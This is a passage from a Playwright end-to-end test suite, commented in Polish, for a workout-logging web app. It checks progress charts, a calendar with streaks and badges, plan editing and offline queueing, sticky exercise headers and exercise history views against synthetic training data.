    assert.deepEqual((({ link, n }) => ({ link, n }))(calls.find(c => c.fn === 'logReadyVideo').args[0]), { link: 'https://drive.google.com/file/d/f1/view', n: 1 });
  }
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 11: postęp ---
// 8 tygodni historii syntetycznej do dziś: przysiad (e1RM rośnie, tydz. 5 słabszy), rwanie, sesje z faktyczną datą, dyspozycja
// PROG_SHIFT=3 przesuwa historię o 3 dni wstecz: sprawdzenie w dowolny dzień, że testy nie zależą od dnia tygodnia
const PROG_SHIFT = +process.env.PROG_SHIFT || 0;
const PROG = (() => {
  const day = n => { const d = new Date(); d.setDate(d.getDate() + n - PROG_SHIFT); const z = x => String(x).padStart(2, '0'); return d.getFullYear() + '-' + z(d.getMonth() + 1) + '-' + z(d.getDate()); };
  const plan = [], logs = [], sessions = [], readiness = [];
  for (let w = 1; w <= 8; w++) {
    const date = day(-7 * (8 - w) - 1), block = w <= 4 ? 'B1' : 'B2', sq = 100 + 2.5 * w - (w === 5 ? 7.5 : 0), sn = 60 + 2.5 * w;
    plan.push({ week: w, day: 'T1', title: 'Siła', date, order: 1, name: 'Przysiad tylny', prio: 'A', sets: 3, reps: '5', pct: 0.8, kg: sq, rpe: 8, note: '', extra: 0, drop: 0, block, group: '', swaps: [] },
      { week: w, day: 'T1', title: 'Siła', date, order: 2, name: 'Rwanie', prio: 'A', sets: 3, reps: '2', pct: w === 8 ? 0.92 : 0.75, kg: sn, rpe: '', note: '', extra: 0, drop: 0, block, group: 'R', swaps: [] });
    if (w === 8) continue;                                                       // bieżący tydzień jeszcze niezrobiony
    for (let s = 1; s <= 3; s++) {
      logs.push({ id: `robert|${w}|T1|1|${s}`, zapisano: date + 'T17:00:00.000Z', cwiczenie: 'Przysiad tylny', tydzien: w, jednostka: 'T1', data: date, nr_cw: 1, seria: s, kg: sq, powt: 5, rpe: 8, wykonane: 'TAK', typ: '' });
      logs.push({ id: `robert|${w}|T1|2|${s}`, zapisano: date + 'T17:20:00.000Z', cwiczenie: 'Rwanie', tydzien: w, jednostka: 'T1', data: date, nr_cw: 2, seria: s, kg: sn, powt: 2, rpe: 8, ocena: 'S', wykonane: 'TAK', typ: w === 3 && s === 3 ? 'FAIL' : '' });
    }
    sessions.push({ id: `robert|${w}|T1`, tydzien: w, jednostka: 'T1', data: date, start: date + 'T16:00:00.000Z', samopoczucie: 4, czas_min: w === 4 ? 80 : 60, rpe_sesji: w === 4 ? 9 : 6 });
    readiness.push({ id: 'robert|' + date, klient: 'robert', data: date, cmj_sr: 40 + (w === 5 ? -3 : w * 0.3), hooper_suma: 12, vbt_test: 1 + w / 100, werdykt: 'Dobra dyspozycja' });
  }
  return Object.assign({}, PRO, { plan, logs, sessions, readiness });
})();

for (const [scheme, simple] of [['light', false], ['dark', true]]) test(`Postęp → Miesiąc ${scheme}${simple ? ' PROSTY' : ''}: kalendarz, dzień, passa, odznaki`, async () => {
  const data = simple ? Object.assign({}, PROG, { cfg: Object.assign({}, PROG.cfg, { simple: true }) }) : PROG;
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="mies"]'); await p.waitForSelector('#postep .mo-g');
  const now = new Date(), mo = now.getFullYear() + '-' + String(now.getMonth() + 1).padStart(2, '0');
  const last = PROG.sessions[PROG.sessions.length - 1].data;                    // ostatni zrobiony (wczoraj − 7 dni)
  assert.equal(await p.$$eval('#postep .mo-d', x => x.length), new Date(now.getFullYear(), now.getMonth() + 1, 0).getDate());
  assert.equal(await p.$eval('[data-pm="1"]', b => b.disabled), true);           // nie dalej niż bieżący miesiąc
  const tiles = await p.$$eval('#postep .dn-t span', x => x.map(e => e.textContent));
  assert.deepEqual(tiles, ['Treningi', 'Czas', simple ? 'Dni' : 'Tonaż']);
  assert.match(await p.textContent('#postep .mo-pa'), /z rzędu/);
  assert.ok(await p.$('#postep .bd.on'));                                        // co najmniej jedna zdobyta odznaka
  assert.match(await p.textContent('#postep'), /Następne/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `miesiac-${simple ? 'prosty' : 'pro'}-${scheme}.png`), fullPage: true }); }
  // dzień z treningiem → lista → otwiera jednostkę na Treningu
  const go = last.slice(0, 7) === mo ? last : null;
  if (!go) await p.click('[data-pm="-1"]');
  await p.click(`[data-md="${last}"]`); await p.waitForSelector('#postep .mo-u');
  assert.match(await p.textContent('#postep .mo-sel'), /Siła/);
  await p.click('#postep .mo-u');
  assert.equal(await p.$eval('#nav [data-tab="trening"]', b => b.getAttribute('aria-current')), 'page');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Postęp ${scheme}: siła z rekordami, objętość ze strefami i kalendarzem, dyspozycja`, async () => {
  const { ctx, p } = await page([], false, { data: PROG, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="sila"]'); await p.waitForSelector('#postep svg.chart');
  const shot = async n => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `postep-${n}-${scheme}.png`), fullPage: true }); } };
  // Siła: 7 punktów, rekordy = każdy nowy szczyt (tydz. 5 słabszy → nie rekord), blok B2 zaznaczony
  assert.deepEqual(await p.$$eval('#p-ex option', o => o.map(x => x.textContent)), ['Przysiad tylny', 'Rwanie']);
  assert.equal((await p.$$('svg.chart .pt')).length, 7);
  assert.equal((await p.$$('svg.chart .pt.pr')).length, 6);
  assert.match(await p.textContent('.stat'), /Najlepsze e1RM\s*144,9/);             // 117,5 kg × (1 + 7/30)
  assert.ok((await p.textContent('svg.chart')).includes('B2'));
  await p.click('svg.chart .hit >> nth=4', { force: true });
  assert.match(await p.textContent('.tip'), /· 129,5 kg$/);                          // tydz. 5: 105 kg × 5 @ RPE 8
  assert.equal((await p.$$('details.tbl tbody tr')).length, 7);
  assert.deepEqual(await a11y(p), []); await shot('sila');
  await p.selectOption('#p-ex', 'Rwanie');
  assert.match(await p.textContent('.stat'), /Najlepsze zaliczone\s*77,5/);
  // Objętość
  await p.click('[data-pt="obj"]');
  assert.equal((await p.$$('svg.chart .tbar')).length, 7);                           // 7 tygodni z treningiem z 12
  assert.ok(await p.$eval('svg.chart .tbar', b => { const r = b.getBoundingClientRect(); return r.height > 40 && r.width > 15 && getComputedStyle(b).display !== 'none'; }), 'słupki widoczne');
  assert.equal((await p.$$('.calg i')).length, 84);
  assert.equal((await p.$$('.calg i.h4')).length, 1);                                // najcięższy dzień: RPE 9 × 80 min
  assert.match(await p.textContent('#postep'), /61–70%.*71–80%/s);
  const z = await p.$$eval('.zbar i', s => s.map(x => x.className));
  assert.deepEqual(z, ['p15']);                                                      // przysiad 80% i rwanie 75% → żółty
  await p.click('.calg i.h4'); assert.match(await p.textContent('.card:last-of-type .tip'), /obciążenie 720/);
  assert.deepEqual(await a11y(p), []); await shot('objetosc');
  // Dyspozycja
  await p.click('[data-pt="dys"]');
  assert.equal((await p.$$('svg.chart')).length, 2);
  assert.ok(await p.$('svg.chart .band'));
  assert.deepEqual(await a11y(p), []); await shot('dyspozycja');
  assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
  await ctx.close();
});

// plan z trzema tygodniami bloku B1 i jednym B2; flaga „edycja” włącza zmiany w jednostce trenera
// data jednostki tygodnia n = dziś + (n − 1) dni: tydzień 1 jest zawsze „dzisiejszy” (stałe daty 1–4.12 psuły test od 2.12, bo aplikacja wybierała tydzień 2)
const EDDAY = week => dayRel(week - 1);
const EDROW = (week, order, name) => ({ week, day: 'T1', title: 'Siła – dół', date: EDDAY(week), order, name, prio: order === 1 ? 'A' : 'B', sets: 3, reps: '5', pct: null, kg: 100, rpe: 8, note: '', extra: null, drop: 0, block: week <= 3 ? 'B1' : 'B2', group: '', swaps: [], infos: [], parts: [] });
const EDIT = Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { edit: true, swap: 'DOWOLNA' }), removed: [],
  plan: [].concat(...[1, 2, 3, 4].map(w => [EDROW(w, 1, 'Przysiad ze sztangą'), EDROW(w, 2, 'Wypychanie nóg na suwnicy')])) });
const EXNAMES = [['Wykroki z hantlami', 'https://example.com/wykroki', 'czworogłowe; pośladki'], ['Wykroki chodzone', '', 'pośladki'], ['Goblet squat', '', 'czworogłowe']];

// przeglądanie bazy po partii w „Dodaj ćwiczenie” (26.11.2026): kafle → partie → lista z filmem / opisem (zdjęcia z cw/opisy.json)
const PKNAMES = [['Bent Row', 'https://example.com/br', 'plecy', 'Bent Over Barbell Row; Wiosłowanie sztangą w opadzie'], ['Alternating Kettlebell Row', '', 'plecy'],
  ['Back Extension', 'https://example.com/be', 'prostowniki grzbietu; pośladki', 'Wyprost na ławce 45°'], ['Lat Pulldown', 'https://example.com/lp', 'plecy', 'Ściąganie drążka wyciągu'],
  ['Wykroki z hantlami', 'https://example.com/wykroki', 'czworogłowe; pośladki'], ['Hang Snatch', 'https://example.com/hs', ''], ['Plank', '', 'brzuch']];
for (const scheme of ['light', 'dark']) test(`Dodaj ćwiczenie ${scheme}: przeglądanie po partii, podgląd opisu, wybór`, async () => {
  const { ctx, p } = await page([], false, { data: EDIT, scheme, api: b => b.fn === 'getExNames' ? PKNAMES : null });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#ed-add'); await p.waitForSelector('#ed-q');
  await p.waitForSelector('#ed-res [data-pkr]');
  assert.deepEqual(await p.$$eval('#ed-res [data-pkr]', b => b.map(x => x.dataset.pkr)), ['nogi', 'plecy', 'brzuch', 'boje']);
  assert.match(await p.textContent('#ed-res [data-pkr="plecy"]'), /4 ćwiczenia ·\s+3/);
  assert.deepEqual(await p.$$eval('#ed-res .pk-ch [data-n]', b => b.map(x => x.dataset.n)), ['Wypychanie nóg na suwnicy', 'Przysiad ze sztangą']);   // z planu
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `partie-kafle-${scheme}.png`) }); }
  await p.click('#ed-res [data-pkr="plecy"]');
  assert.equal(await p.textContent('#ed-res .pk-h b'), 'Plecy');
  assert.equal(await p.getAttribute('#ed-q', 'placeholder'), 'szukaj w: Plecy');
  assert.deepEqual(await p.$$eval('#ed-res .pk-ch [data-pkp]', b => b.map(x => x.textContent)), ['Wszystkie 4', 'plecy 3', 'prostowniki 1']);
  assert.deepEqual(await p.$$eval('#ed-res .pk-n', b => b.map(x => x.dataset.n)), ['Lat Pulldown', 'Bent Row', 'Back Extension', 'Alternating Kettlebell Row']);
  assert.equal(await p.textContent('#ed-res .pk-n[data-n="Bent Row"] b'), 'Wiosłowanie sztangą w opadzie');
  assert.equal(await p.getAttribute('#ed-res .pk-r:has([data-n="Bent Row"]) a.pk-v', 'href'), 'https://example.com/br');
  await p.fill('#ed-q', 'wiosl'); await p.dispatchEvent('#ed-q', 'input');            // szukanie w obrębie partii
  assert.deepEqual(await p.$$eval('#ed-res .pk-n', b => b.map(x => x.dataset.n)), ['Bent Row']);
  assert.equal(await p.textContent('#ed-res .pk-h small'), '1 z 4');
  await p.fill('#ed-q', ''); await p.dispatchEvent('#ed-q', 'input');
  await p.click('#ed-res [data-pkp="plecy"]');
  await p.waitForSelector('#ed-res [data-pkv="Alternating Kettlebell Row"]');        // opis z cw/opisy.json
  await p.click('#ed-res [data-pkv="Alternating Kettlebell Row"]');
  await p.waitForSelector('#ed-res .pk-pv .fxk li');
  assert.equal((await p.$$('#ed-res .pk-pv img')).length, 2);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') {
    await p.locator('#ed-res .pk-h').scrollIntoViewIfNeeded(); await p.screenshot({ path: path.join(SCREENS, `partie-lista-${scheme}.png`) });
    await p.locator('#ed-res .pk-pv').scrollIntoViewIfNeeded(); await p.screenshot({ path: path.join(SCREENS, `partie-opis-${scheme}.png`) });
  }
  await p.click('#ed-res .pk-pv .pk-ok');
  assert.equal(await p.textContent('#ed-sel'), 'Wybrane: Alternating Kettlebell Row');
  assert.equal(await p.$eval('#ed-ok', b => b.disabled), false);
  assert.ok(await p.$('#ed-res [data-pkr]'));                                       // po wyborze z powrotem kafle
  await ctx.close();
});

test('Zmiany w jednostce bez flagi „edycja”: nie ma „+ ćwiczenie” ani „Usuń z treningu”', async () => {
  const { ctx, p } = await page([], false, { data: Object.assign({}, EDIT, { cfg: Object.assign({}, EDIT.cfg, { edit: false }) }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('#ed-add'), null);
  await p.click('.card[data-card="2"] [data-more]'); await p.waitForSelector('#sheet [data-skip]');
  assert.equal(await p.$('#sheet [data-del]'), null);
  await p.click('#sheet [data-swap]'); await p.waitForSelector('#sw-ok');
  assert.equal(await p.$('#sheet [data-len]'), null);                               // zamiana bez pytania „na jak długo”
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Zmiany w jednostce ${scheme}: dodanie na stałe, usunięcie i przywrócenie, zamiana na stałe`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: EDIT, scheme, api: b => b.fn === 'getExNames' ? EXNAMES : null });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  // 1. dodanie ćwiczenia z bazy, na stałe: ten trening i dwa kolejne tygodnie bloku B1 (tydz. 4 to już B2)
  await p.click('#ed-add'); await p.waitForSelector('#ed-q');
  assert.equal(await p.$eval('#ed-ok', b => b.disabled), true);
  await p.waitForFunction(() => EXN.list.length > 0);
  await p.fill('#ed-q', 'wykr'); await p.dispatchEvent('#ed-q', 'input');
  assert.deepEqual(await p.$$eval('#ed-res .opt', b => b.map(x => x.textContent.trim())), ['Wykroki z hantlamifilm', 'Wykroki chodzone', '+ Własna nazwa: „wykr”']);
  await p.click('#ed-res [data-n="Wykroki z hantlami"]');
  assert.equal(await p.textContent('#ed-sel'), 'Wybrane: Wykroki z hantlami');
  await p.fill('#ed-sets', '2'); await p.fill('#ed-kg', '12,5');
  await p.click('#sheet [data-len="1"]');
  assert.equal(await p.getAttribute('#sheet [data-len="1"]', 'aria-pressed'), 'true');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `edycja-dodaj-${scheme}.png`) }); }
  await p.click('#ed-ok'); await p.waitForSelector('.card[data-card="51"]');
  assert.equal(await p.textContent('#toast'), 'Dodano: Wykroki z hantlami (ten trening i 2 kolejne).');
  const add = (await callsOf(calls, 'editPlan', 1))[0];
  assert.deepEqual([add.op, add.week, add.day, add.name, add.sets, add.reps, add.kg, add.forever], ['add', 1, 'T1', 'Wykroki z hantlami', '2', '10', '12,5', true]);
  assert.deepEqual(await p.evaluate(() => PLAN.filter(r => r.added).map(r => [r.week, r.order, r.sets, r.kg])), [[1, 51, 2, 12.5], [2, 51, 2, 12.5], [3, 51, 2, 12.5]]);
  assert.ok(await p.$('.card[data-card="51"] .infb'));                              // film „Jak wykonać” z bazy od razu
  assert.equal(await p.textContent('#st-sets'), '0/8');                             // 3 + 3 + 2 serie
  // serię dodanego ćwiczenia zapisuje się jak każdą inną
  await p.click('.set[data-o="51"][data-s="1"] .ok');
  const ls = (await callsOf(calls, 'logSet', 1)).pop();
  assert.deepEqual([ls.order, ls.set, ls.name, ls.kg, ls.reps], [51, 1, 'Wykroki z hantlami', 12.5, 10]);
  await p.evaluate(() => stopRest());
  // 2. usunięcie ćwiczenia z planu, tylko ten trening: karta znika, na dole „Przywróć”
  await p.click('.card[data-card="2"] [data-more]'); await p.click('#sheet [data-del]'); await p.waitForSelector('#ed-del');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `edycja-usun-${scheme}.png`) });
  await p.click('#ed-del'); await p.waitForSelector('.ed-rm');
  assert.equal(await p.$('.card[data-card="2"]'), null);
  assert.deepEqual((await callsOf(calls, 'editPlan', 2))[1], { op: 'del', week: 1, day: 'T1', order: 2, forever: false });
  assert.match(await p.textContent('.ed-rm'), /Usunięte z tego treningu\s*Wypychanie nóg na suwnicy\s*Przywróć/);
  assert.equal(await p.evaluate(() => PLAN.filter(r => r.name === 'Wypychanie nóg na suwnicy').length), 3);   // w kolejnych tygodniach zostało
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { await p.$eval('.ed-rm', e => { document.querySelector('#toast').style.display = 'none'; e.scrollIntoView({ block: 'center' }); }); await p.screenshot({ path: path.join(SCREENS, `edycja-usuniete-${scheme}.png`) }); }
  await p.click('[data-undel="2"]'); await p.waitForSelector('.card[data-card="2"]');
  assert.equal(await p.$('.ed-rm'), null);
  assert.deepEqual((await callsOf(calls, 'editPlan', 3))[2], { op: 'undel', week: 1, day: 'T1', order: 2 });
  // 3. zamiana na stałe: dziś przez Log (jak dotąd), w kolejnych tygodniach bloku inna nazwa w planie
  await p.click('.card[data-card="1"] [data-more]'); await p.click('#sheet [data-swap]'); await p.waitForSelector('#sw-q');
  await p.fill('#sw-q', 'gob'); await p.dispatchEvent('#sw-q', 'input'); await p.click('#sw-res [data-to="Goblet squat"]');
  await p.click('#sheet [data-why]'); await p.click('#sheet [data-len="1"]'); await p.click('#sw-ok');
  await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.match(await p.textContent('#toast'), /Zamieniono na: Goblet squat\. Także w kolejnych tygodniach: 2\./);
  const sw = (await callsOf(calls, 'editPlan', 4))[3];
  assert.deepEqual([sw.op, sw.week, sw.day, sw.order, sw.to, sw.forever], ['swap', 1, 'T1', 1, 'Goblet squat', true]);
  assert.deepEqual(await p.evaluate(() => PLAN.filter(r => r.order === 1).map(r => r.week + ':' + r.name)), ['1:Przysiad ze sztangą', '2:Goblet squat', '3:Goblet squat', '4:Przysiad ze sztangą']);
  assert.match(await p.textContent('.card[data-card="1"] .cn'), /Goblet squat/);    // bieżąca jednostka: zamiana jak dotąd
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Zmiany w jednostce bez sieci: kolejka, po ponownym otwarciu zmiana zostaje; ostatniego ćwiczenia nie da się usunąć', async () => {
  const { ctx, p } = await page([], false, { data: EDIT, api: b => b.fn === 'getExNames' ? EXNAMES : null });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.click('#ed-add'); await p.fill('#ed-q', 'Plank boczny'); await p.dispatchEvent('#ed-q', 'input'); await p.click('#ed-res .ow-new');
  await p.fill('#ed-sets', '0'); await p.click('#ed-ok');
  assert.equal(await p.textContent('#ed-err'), 'Serie 1–40 i powtórzenia.');        // błąd w oknie, nic nie wysłane
  await p.fill('#ed-sets', '2'); await p.fill('#ed-reps', '30 s'); await p.click('#ed-ok'); await p.waitForSelector('.card[data-card="51"]');
  await p.click('.card[data-card="2"] [data-more]'); await p.click('#sheet [data-del]'); await p.click('#sheet [data-len="1"]'); await p.click('#ed-del');
  await p.waitForSelector('.ed-rm');
  // wpis trafia do kolejki dopiero po odrzuconym zapytaniu (send → catch), czyli chwilę po zmianie na ekranie
  await p.waitForFunction(() => (JSON.parse(localStorage.getItem('q_kabc') || '[]')).length >= 2);
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')))).map(x => x.fn + ':' + x.payload.op + ':' + !!x.payload.forever), ['editPlan:add:false', 'editPlan:del:true']);
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');                  // dane z pamięci telefonu + kolejka
  assert.deepEqual(await p.$$eval('.card[data-card]', c => c.map(x => x.dataset.card)), ['1', '51']);
  // dodane i od razu usunięte bez sieci: po kolejnym otwarciu nie wraca i nie dubluje się
  await p.click('#ed-add'); await p.fill('#ed-q', 'Mostek'); await p.dispatchEvent('#ed-q', 'input'); await p.click('#ed-res .ow-new'); await p.click('#ed-ok'); await p.waitForSelector('.card[data-card="52"]');
  await p.click('.card[data-card="52"] [data-more]'); await p.click('#sheet [data-del]'); await p.click('#ed-del'); await p.waitForSelector('.card[data-card="52"]', { state: 'detached' });
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(await p.$$eval('.card[data-card]', c => c.map(x => x.dataset.card)), ['1', '51']);
  assert.equal(await p.evaluate(() => PLAN.filter(r => r.name === 'Wypychanie nóg na suwnicy').map(r => r.week).join()), '4');   // na stałe: zostało tylko w bloku B2
  assert.match(await p.textContent('.card[data-card="51"]'), /sek\./);              // ćwiczenie na czas
  // zostaje jedno ćwiczenie z planu i jedno dodane: po usunięciu dodanego ostatniego już się nie da
  await p.click('.card[data-card="51"] [data-more]'); await p.click('#sheet [data-del]'); await p.click('#ed-del'); await p.waitForSelector('.card[data-card="51"]', { state: 'detached' });
  await p.click('.card[data-card="1"] [data-more]'); await p.click('#sheet [data-del]');
  assert.match(await p.textContent('#toast'), /jedyne ćwiczenie/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Przypięta nazwa ćwiczenia ${scheme}: przy przewijaniu długiej karty nazwa zostaje u góry bez zmiany wyglądu i znika z końcem karty`, async () => {
  const row = (order, name, sets) => ({ week: 1, day: 'T1', title: 'Siła', date: '2026-12-01', order, name, prio: 'A', sets, reps: '3', pct: null, kg: 60, rpe: 8, note: '', extra: null, drop: 0, group: '', swaps: [], infos: [], parts: [] });
  const data = Object.assign({}, PRO, { plan: [row(1, 'Hang power snatch poniżej kolan z pauzą', 12), row(2, 'Przysiad', 12)] });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const st = () => p.evaluate(() => [...document.querySelectorAll('.card[data-card] > .ch')].map(ch => { const r = ch.getBoundingClientRect(), n = ch.querySelector('.cn').getBoundingClientRect();
    return { stuck: ch.classList.contains('stuck'), top: Math.round(r.top), h: Math.round(r.height), nameH: Math.round(n.height), head: Math.round(Math.max(0, document.querySelector('header').getBoundingClientRect().bottom)) }; }));
  const cardTop = n => p.evaluate(o => Math.round(document.querySelector(`.card[data-card="${o}"]`).getBoundingClientRect().top + scrollY), n);
  const to = async y => { await p.evaluate(v => window.scrollTo(0, v), y); await p.waitForTimeout(350); };
  let s = await st();
  assert.deepEqual(s.map(x => x.stuck), [false, false]);                            // na górze strony nic nie jest przypięte
  assert.ok(s[0].nameH > 40);                                                       // długa nazwa w karcie w dwóch liniach
  // granica przypięcia (zgłoszenie 22.11): tuż przed i tuż po przypięciu nazwa wygląda tak samo i stoi w tym samym miejscu
  const shot = async n => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `przypieta-${n}-${scheme}.png`) }); } };
  const name = () => p.evaluate(() => { const n = document.querySelector('.card[data-card="1"] .ch .cn'), r = n.getBoundingClientRect(), cs = getComputedStyle(n);
    return { y: Math.round(r.top), h: Math.round(r.height), fs: cs.fontSize, ell: n.scrollWidth > n.clientWidth }; });
  await to(await cardTop(1) - 2); const n0 = await name(); s = await st(); assert.equal(s[0].stuck, false); await shot('przed');
  await to(await cardTop(1) + 2); const n1 = await name(); s = await st(); assert.equal(s[0].stuck, true); await shot('po');
  assert.deepEqual([n1.fs, n1.h, n1.ell], [n0.fs, n0.h, false], JSON.stringify([n0, n1]));
  assert.ok(n1.y <= n0.y && n0.y - n1.y <= 4, JSON.stringify([n0, n1]));          // przesunięcie najwyżej o przewinięte 4 px
  const firstRow = () => p.evaluate(() => Math.round(document.querySelector('.card[data-card="1"] .rx').getBoundingClientRect().top));
  await to(await cardTop(1) + 60); const r0 = await firstRow(); await to(await cardTop(1) + 64); assert.equal(await firstRow(), r0 - 4);   // treść pod nazwą jedzie równo
  // przewinięcie w dół w środek pierwszej karty: górny pasek schowany, nazwa na samej górze, cała (dwie linie, bez wielokropka)
  await to(await cardTop(1) + 400); s = await st();
  assert.deepEqual([s[0].stuck, s[0].top, s[0].head, s[1].stuck], [true, 0, 0, false]);
  assert.deepEqual([s[0].nameH, (await name()).ell], [n0.h, false], JSON.stringify(s[0]));
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `przypieta-${scheme}.png`) }); }
  // ikony w przypiętym pasku działają: „⋯” otwiera akcje tego ćwiczenia
  await p.click('.card[data-card="1"] .ch [data-more]'); await p.waitForSelector('#sheet [data-mnote]');
  assert.match(await p.textContent('#sheet-t'), /Hang power snatch/);
  await p.click('#sheet [data-close]');
  // lekko w górę: górny pasek wraca, nazwa siedzi tuż pod nim
  await to(await cardTop(1) + 340); s = await st();
  assert.ok(s[0].head > 40 && s[0].stuck && Math.abs(s[0].top - s[0].head) <= 1, JSON.stringify(s[0]));
  // dalej w dół, do drugiej karty: pierwsza nazwa odjechała z kartą, przypięta jest druga
  await to(await cardTop(2) + 300); s = await st();
  assert.deepEqual([s[0].stuck, s[1].stuck, s[1].top], [false, true, 0]);
  assert.ok(s[0].top < 0);
  // zwinięta karta nie przypina nazwy
  await p.click('.card[data-card="2"] .ch .fold-c'); await p.waitForTimeout(100);
  assert.equal((await st())[1].stuck, false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Historia ćwiczenia ${scheme}: „Ostatnio” otwiera okno z wykresem i 5 ostatnimi treningami`, async () => {
  const { ctx, p } = await page([], false, { data: PROG, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal((await p.textContent('.card[data-card="1"] .last')).trim(), 'Ostatnio: 117,5 kg × 5 · RPE 8');
  assert.deepEqual(await a11y(p), []);                                              // przycisk „Ostatnio” ma ≥ 44 px
  await p.click('.card[data-card="1"] .last'); await p.waitForSelector('#sheet .hx-r');
  assert.match(await p.textContent('#sheet .sub'), /Przysiad tylny · ostatnie 5 treningów/);
  assert.equal((await p.$$('#sheet .hx-r')).length, 5);                             // z 7 zrobionych tygodni pokazujemy 5
  assert.equal((await p.$$('#sheet svg.chart .pt')).length, 5);
  assert.equal((await p.$$('#sheet svg.chart .pt.pr')).length, 4);                  // tydz. 5 był słabszy → nie rekord; liczone z całej historii
  const first = (await p.textContent('#sheet .hx-r')).replace(/\s+/g, ' ').trim();
  assert.match(first, /117,5 × 5 · 5 · 5 117,5 kg × 5 ?RPE 8$/);
  assert.equal((await p.$$('#sheet .hx-r .key.pr')).length, 4);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `historia-${scheme}.png`) }); }
  await p.click('#sheet [data-close]');
  // boje: najlepsze zaliczone kg zamiast e1RM, ocena podejścia słownie, nieudana jako ✕
  await p.click('.card[data-card="2"] .last'); await p.waitForSelector('#sheet .hx-r');
  assert.match(await p.textContent('#sheet .dn-s'), /Najlepsze zaliczone/);
  assert.match((await p.textContent('#sheet .hx-r')).replace(/\s+/g, ' '), /77,5 × 2 · 2 · 2 77,5 kg × 2 ?Średnio/);
  assert.match(await p.textContent('#sheet'), /67,5 × 2 · 2 · ✕/);                   // tydz. 3: trzecie podejście spalone
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Historia ćwiczenia: bez wcześniejszych treningów nie ma „Ostatnio”; jeden trening = lista bez wykresu; PROSTY słownie', async () => {
  const none = await page([]);
  await none.p.goto(base + '?k=kabc'); await none.p.waitForSelector('.set[data-o="1"]');
  assert.equal(await none.p.$('.last'), null);
  await none.ctx.close();
  const data = Object.assign({}, DATA, { plan: DATA.plan.concat(DATA.plan.map(r => Object.assign({}, r, { week: 2, date: '2026-10-13' }))),
    logs: [{ id: 'robert|1|T1|1|1', zapisano: '2026-10-06T17:00:00.000Z', cwiczenie: 'Wyciskanie sztangi na ławce płaskiej', tydzien: 1, jednostka: 'T1', data: '2026-10-06', nr_cw: 1, seria: 1, kg: 50, powt: 8, rpe: 9, wykonane: 'TAK', typ: '' }],
    sessions: [{ id: 'robert|1|T1', tydzien: 1, jednostka: 'T1', data: '2026-10-06', czas_min: 50 }] });
  const { ctx, p } = await page([], false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.last'); await p.waitForSelector('#sheet .hx-r');
  assert.match(await p.textContent('#sheet .sub'), /ostatni trening/);
  assert.equal(await p.$('#sheet svg.chart'), null);
  assert.match((await p.textContent('#sheet .hx-r')).replace(/\s+/g, ' '), /wt 06\.10 50 × 8 50 kg × 8 ?Ciężko/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// ekran „Dziś” (30.11.2026): po „Zakończ i zapisz” i przy otwarciu aplikacji, gdy na dziś nie ma nic do zrobienia
const HOMED = () => Object.assign({}, DATA, { sessions: [], plan: DATA.plan.concat([Object.assign({}, DATA.plan[0], { day: 'T2', title: 'FBW B', date: '2026-10-08' })]) });
for (const scheme of ['light', 'dark']) test(`Ekran Dziś ${scheme}: po zapisie „Gotowe” chowa trening, następny, powrót z dolnego menu i po ponownym otwarciu`, async () => {
  const calls = [], data = HOMED();
  const { ctx, p } = await page(calls, false, { data, scheme, home: true, api: b => { if (b.fn === 'logSession') data.sessions.push({ id: 'robert|1|T1', tydzien: 1, jednostka: 'T1', czas_min: 48, start: b.args[0].start, samopoczucie: 4 }); } });
